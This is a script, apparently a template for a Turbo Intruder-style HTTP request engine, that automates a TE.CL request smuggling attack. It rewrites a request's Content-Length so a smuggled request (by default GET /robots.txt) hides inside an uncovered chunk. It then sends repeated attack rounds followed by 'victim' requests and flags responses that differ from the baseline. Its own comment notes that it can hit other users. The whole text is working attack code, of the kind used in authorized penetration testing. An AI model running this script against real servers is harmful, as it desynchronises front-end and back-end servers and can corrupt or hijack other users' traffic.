// TE.CL request smuggling (HTTP Request Smuggler TE-CL): target.req as for smuggle-cl-te. The smuggled request (base_input, default a GET /robots.txt) becomes a chunk the Content-Length does not cover; 5 rounds of that attack then 6 plain copies; keeps responses unlike 3 baseline copies. Can hit other users.
fn queue_requests(target, wordlists) {
    let engine = request_engine(#{ endpoint: target.endpoint, concurrent_connections: 5, requests_per_connection: 1, resume_ssl: false, timeout: 10, pipeline: false, max_retries_per_request: 0 });
    let head_len = target.req.index_of("\r\n\r\n") + 4;
    let head = target.req.sub_string(0, head_len);
    let length = regex_find("Content-Length: [0-9]+", head);
    if length == () || target.req.sub_string(head_len) != "0\r\n\r\n" { throw "smuggle-te-cl: target.req needs a Content-Length header and the body 0\\r\\n\\r\\n"; }
    // The default swallows the chunk end and the first 5 bytes of the next request as its body.
    let prefix = if target.base_input == "" { "GET /robots.txt HTTP/1.1\r\nHost: " + target.endpoint.split("://")[1] + "\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 15\r\n\r\nx=1" } else { target.base_input };
    if !prefix.contains("\r") { prefix.replace("\n", "\r\n"); }
    let size = prefix.len().to_hex();
    // The back-end reads only the chunk-size line as the body; the chunk is its next request.
    head.replace(length, "Content-Length: " + (size.len() + 2));
    let attack = head + size + "\r\n" + prefix + "\r\n0\r\n\r\n";
    engine.set_state("learnt", 0);
    for i in 0..3 { engine.queue(target.req, (), #{ learn: 1, label: "baseline" }); }
    while engine.state("learnt") < 3 { sleep(50); }
    for turn in 0..5 {
        engine.queue(attack, (), #{ label: "attack", fix_content_length: false });
        for i in 0..6 {
            engine.queue(target.req, (), #{ label: "victim" });
            sleep(50);
        }
        sleep(1000);
    }
}
fn handle_response(req, interesting) {
    if req.label == "baseline" {
        let engine = req.engine;
        engine.set_state("learnt", engine.state("learnt") + 1);
    } else if interesting {
        table.add(req);
    }
}
